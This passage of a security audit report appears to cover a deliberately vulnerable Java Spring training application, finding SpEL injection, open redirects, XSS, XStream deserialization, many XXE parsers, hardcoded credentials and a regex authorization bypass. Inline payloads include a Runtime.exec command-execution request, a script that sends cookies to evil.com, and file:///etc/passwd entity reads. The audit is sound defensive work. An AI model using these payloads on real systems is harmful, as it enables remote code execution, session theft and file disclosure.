- **Explanation**: Although a `TemplateParserContext` is used, the attacker fully controls the template string, so they simply wrap their payload in the template delimiters `#{...}`. The expression is evaluated against an explicitly created `StandardEvaluationContext`, which allows type references and arbitrary method invocation. An attacker sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('touch /tmp/pwned')}` to execute arbitrary commands. The `TemplateParserContext` provides no security boundary here — only replacing `StandardEvaluationContext` with `SimpleEvaluationContext` (as done in the `/spel/sec` endpoint) mitigates it. Impact is unauthenticated remote code execution and full server compromise.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect in Spring "redirect:" return value
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The attacker-controlled `url` parameter is concatenated directly to the Spring `redirect:` prefix with no validation. A victim clicking a crafted link such as `https://victim-app.com/urlRedirect/redirect?url=http://evil.com` (or `url=//evil.com`) is redirected to an attacker-controlled domain. This enables phishing campaigns that leverage the trusted application domain, and can break OAuth/OAuth2 or SSO flows that redirect back to a URL taken from a request parameter, potentially leaking authorization codes/tokens to the attacker.

### [MEDIUM] Open Redirect via attacker-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is written directly into the HTTP `Location` header without any validation or whitelist check. An attacker can send victims a link like `https://victim-app.com/urlRedirect/setHeader?url=http://evil.com`, and the server responds with `301` redirecting the browser to the attacker's site. Because the redirect is issued with a 301 status from the trusted domain, it is effective for phishing and for abusing redirect-based authentication flows (token/code leakage). Since the value is set via `setHeader`, header injection via CRLF is normally mitigated by the container, but the open redirect itself is fully exploitable.

### [MEDIUM] Open Redirect via HttpServletResponse.sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed unvalidated to `sendRedirect()`, allowing redirection to any absolute URL supplied by the attacker (e.g., `?url=http://evil.com` or `?url=//evil.com`). An attacker can abuse the trusted application as a redirector for phishing, malware distribution, or to bypass URL filters/SSRF protections that whitelist the victim domain, since the initial hop appears legitimate. The secure variant in the same file (`/sendRedirect/sec`) demonstrates the correct fix — validating the URL against a whitelist via `SecurityUtil.checkURL()` — which these three endpoints lack.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unfiltered query parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body without any HTML encoding or output sanitization. Since the method returns `String` with `@ResponseBody`, Spring writes the raw value with a default content type, and the browser will render it as HTML/JavaScript. An attacker can craft a URL like `http://host/xss/reflect?xss=<script>document.location='http://evil.com/?c='+document.cookie</script>` and trick a victim into clicking it, leading to session hijacking, credential theft, or defacement in the context of the application's origin.

### [HIGH] Stored XSS via unsanitized cookie round-trip
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44` (store) and `src/main/java/org/joychou/controller/XSS.java:57-59` (show)
- **CWE**: CWE-79
- **Evidence**:
```java
// Step 1: stores raw user input into a cookie
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}

// Step 2: returns the cookie value unencoded
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: User-supplied input is persisted into the `xss` cookie without validation (step 1) and later reflected verbatim into the response body (step 2). An attacker delivers a payload via `/xss/stored/store?xss=<img src=x onerror=alert(document.domain)>`, which sets the malicious cookie in the victim's browser. When the victim subsequently visits `/xss/stored/show`, the payload is rendered and executes. Because the payload is stored in a cookie rather than a one-time URL, the XSS persists across requests, increasing the likelihood of exploitation (e.g., drive-by keylogging or session theft on every visit to the endpoint). Note that the cookie is also set without the `HttpOnly` flag, allowing JavaScript to read it, compounding the impact.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization of attacker-controlled XML leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The unauthenticated `/xstream` endpoint takes the raw request body and passes it directly to `XStream.fromXML()`. Line 28 grants `AnyTypePermission.ANY`, which completely disables XStream's security framework, allowing the deserialization of arbitrary Java types from attacker-supplied XML. An attacker can send a crafted XML document (with `Content-Type: application/xml`) that instantiates arbitrary classes and triggers gadget chains (e.g., `ProcessBuilder`/`EventHandler`-based chains such as those exploited in CVE-2021-21344 and CVE-2021-29505), resulting in remote code execution on the server. Because the type whitelist is removed, this is exploitable regardless of the XStream library version — the code comment itself confirms this. The fix is to remove `AnyTypePermission.ANY` and instead whitelist only the concrete types that must be deserialized (e.g., `xstream.allowTypes(...)`), ideally on an updated XStream version.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in `/xxe/xmlReader/vuln` — XMLReader with external entity resolution enabled
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint parses fully attacker-controlled XML (raw POST body) with a default `XMLReader`, which resolves external entities. An attacker submits a payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` to make the server read local files, or `http://internal-host/...` to perform SSRF against internal services. Since the parsed result is not reflected in the response, exfiltration is done out-of-band via external DTD/parameter entities pointing to an attacker-controlled server. Impact: arbitrary file read on the server, internal port scanning/SSRF, and potential credential theft (e.g., cloud metadata endpoint).

### [HIGH] XXE in `/xxe/SAXBuilder/vuln` — JDOM2 SAXBuilder without hardened features
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated with default settings (DTDs and external entities allowed) and fed attacker-controlled XML. An attacker can define external entities referencing `file://` or `ftp/http://` URLs to read arbitrary local files or perform SSRF; file contents are exfiltrated out-of-band via parameter-entity OOB technique because the response does not echo parsed values.

### [HIGH] XXE in `/xxe/SAXReader/vuln` — dom4j SAXReader without hardened features
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default configuration parses untrusted XML, resolving external general and parameter entities. An attacker can read arbitrary files (`file:///etc/passwd`, application config files, private keys) and reach internal network services (SSRF), exfiltrating data out-of-band through an attacker-controlled host referenced in the external DTD.

### [HIGH] XXE in `/xxe/SAXParser/vuln` — default SAXParserFactory without hardened features
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` is used with defaults, so DTD processing and external entity resolution remain enabled while parsing attacker-supplied XML. Exploitation yields arbitrary local file read and SSRF; data is exfiltrated out-of-band (blind XXE) via external parameter entities.

### [HIGH] XXE in `/xxe/Digester/vuln` — Apache Commons Digester parsing untrusted XML
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Commons Digester wraps a default SAX parser with external entities enabled and parses the raw attacker-controlled request body. An attacker can supply a DOCTYPE with external entities to read local files or perform SSRF against internal services, exfiltrating content out-of-band since the parse result is not reflected.

### [HIGH] XXE with in-band file read in `/xxe/DocumentBuilder/vuln` — parsed entity content returned to the client
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: A default `DocumentBuilderFactory` (external entities and DTDs allowed) parses the raw request stream, and — unlike the other endpoints — the parsed node text is returned directly in the HTTP response. An attacker sends `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo><bar>&xxe;</bar></foo>` and receives the file contents in the response body, giving a trivially exploitable, non-blind arbitrary file read (also usable for SSRF via `http://` entities).

### [HIGH] XInclude/XXE in `/xxe/DocumentBuilder/xinclude/vuln` — XInclude-aware parser on untrusted input
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The factory is explicitly made XInclude-aware while DTDs/external entities are left enabled and no `disallow-doctype-decl` protection is applied. An attacker can abuse `<xi:include href="file:///etc/passwd" parse="text"/>` to embed local file contents into the document, or reference `http://` URLs for SSRF. Resolved values are logged via the `response()` helper, so exfiltration is possible out-of-band (or via log access), enabling arbitrary file read and internal network probing.

### [HIGH] XXE in `/xxe/XMLReader/vuln` — XMLReader obtained from default SAXParser without hardened features
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` retrieved from a default `SAXParser` retains external entity resolution and parses attacker-controlled XML. Exploitation is identical to the other blind XXE endpoints: arbitrary local file read and SSRF, with out-of-band exfiltration through an external DTD hosted on an attacker-controlled server.

### [HIGH] XXE in `/xxe/DocumentHelper/vuln` — dom4j `DocumentHelper.parseText` on untrusted XML
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` resolves external entities in dom4j versions prior to 2.1.1 (the in-code comment confirms the only fix is upgrading dom4j to ≥ 2.1.1, i.e., a vulnerable version is in use). An attacker posts XML with an external entity to read arbitrary files or perform SSRF; the result is not reflected, so exfiltration is performed out-of-band via parameter entities.

### [HIGH] XXE via XMLBeam projection (CVE-2018-1259) in `/xxe/xmlbeam/vuln` with reflected entity content
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
...
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: This is the known CVE-2018-1259 pattern: Spring Data `@ProjectedPayload` with XMLBeam ≤ 1.4.14 evaluates XPath over attacker XML using a parser that resolves external entities. An attacker sends `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><userName>&xxe;</userName>`; the entity is resolved during unmarshalling and the resulting file content is reflected back in the `hello, ...!` response, providing a direct, non-blind arbitrary file read and SSRF primitive.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The unauthenticated endpoint `POST /ooxml/readxlsx` parses an attacker-supplied XLSX file. An XLSX is a ZIP archive of XML parts (e.g. `[Content_Types].xml`, `sharedStrings.xml`, `workbook.xml`). With poi-ooxml ≤ 3.10 (the vulnerable dependency this code targets, as documented in the class javadoc), POI parses these XML parts with default parser settings that do not disable external entities. An attacker uploads a crafted `.xlsx` containing e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` (or `http://internal-host:port/` for SSRF). The entity is resolved during parsing and the resolved content is embedded into cell values, which the endpoint returns directly in the HTTP response via `sbResult.toString()`, yielding in-band arbitrary file disclosure and internal network requests (SSRF).

### [MEDIUM] Zip-bomb denial of service when parsing untrusted XLSX
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-409
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: With poi-ooxml ≤ 3.14 (per the class javadoc, 3.15+ is the fixed version), POI lacks the decompression-ratio protections (`ZipSecureFile` hardening) against XML zip bombs. The endpoint accepts an unauthenticated multipart upload with no file-size limit and streams it straight into `XSSFWorkbook`, so a few-kilobyte crafted `.xlsx` that decompresses to gigabytes of XML exhausts heap/CPU on the request thread, causing denial of service.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) injection via malicious XLSX upload (vulnerable xlsx-streamer)
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint passes a fully attacker-controlled uploaded file to `com.monitorjbl:xlsx-streamer`'s `StreamingReader`. An XLSX file is a ZIP archive containing XML parts (e.g., `xl/workbook.xml`, `xl/sharedStrings.xml`). Versions of xlsx-streamer below 2.1.0 parse these XML parts with POI's SAX parser without disabling external entity resolution, so an attacker can craft an XLSX whose embedded XML contains a malicious DTD, e.g. `<!DOCTYPE workbook [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` (the code's own comment notes the fix is upgrading to 2.1.0+). When the server opens the file, the parser resolves the external entities, allowing: arbitrary local file read (exfiltrated out-of-band via FTP/HTTP entities or reflected through parser errors), SSRF against internal services (e.g., cloud metadata endpoints), and denial-of-service via entity expansion ("billion laughs"). The endpoint requires no authentication and no file-content validation, so any remote attacker can exploit it by uploading a crafted `.xlsx`.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext in-memory credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded in source code in plaintext, including an `admin` account with the trivially guessable password `admin123`. Anyone with access to the source code or the compiled artifact (JAR contains the `.class` strings) obtains valid ADMIN credentials. Since the passwords are not hashed (no `PasswordEncoder`), they are also recoverable directly from the binary. An attacker logging in as `admin` gains full ADMIN privileges over the application.

### [HIGH] Authorization bypass via regex matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
// CVE-2022-22978漏洞代码
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` compiles the pattern without `Pattern.DOTALL`, so `.` does not match newline characters. On servlet containers that accept newline characters in the request path, an attacker sends a request such as `GET /black_path%0a` (or a raw `\n` in the request target). The regex `/black_path.*` fails to fully match the path containing the newline, so the `denyAll()` rule is skipped and the request falls through to the generic `anyRequest().authenticated()` rule. An authenticated low-privilege user (e.g., role `USER`) can therefore access paths that are supposed to be forbidden to everyone, bypassing the access-control blacklist. This is exactly the exploitable pattern of CVE-2022-22978 (fixed in Spring Security 5.5.7/5.6.4+ by using DOTALL matching).

### [MEDIUM] CSRF protection globally disabled by default and only enforced for whitelisted HTTP methods
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:53`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: CSRF enforcement is behind a global kill-switch that is initialized to `false` (and in the shipped configuration of this project is set to `false`), so the `requireCsrfProtectionMatcher` returns `false` for every request and no CSRF token is ever validated. The application uses cookie/session authentication (form login plus `rememberMe()`), so an attacker can host a page that submits forged POST requests (e.g., password change, data modification) with the victim's cookies and they will be accepted. Even when the toggle is enabled, only the methods listed in `joychou.security.csrf.method` (default `POST`) are checked, so state-changing `PUT`/`DELETE`/`PATCH` endpoints are permanently unprotected against CSRF.

## src/main/resources/logback-online.xml

### [LOW] JMX-based runtime reconfiguration of logging enabled
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-306
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers the Logback `JMXConfigurator` MBean on the platform MBean server, exposing unauthenticated-by-design management operations such as `setLoggerLevel`, `reload`, and changing appenders at runtime. If the JVM is started with a remote JMX connector (e.g., `-Dcom.sun.management.jmxremote.port=...`) without authentication/SSL — a very common misconfiguration — an attacker with network access to the JMX port can disable or redirect logging (destroying audit trails to cover their tracks) or reconfigure appenders to exfiltrate log data to a server they control. Removing the tag, or ensuring JMX is restricted to localhost with authentication, eliminates the exposure.
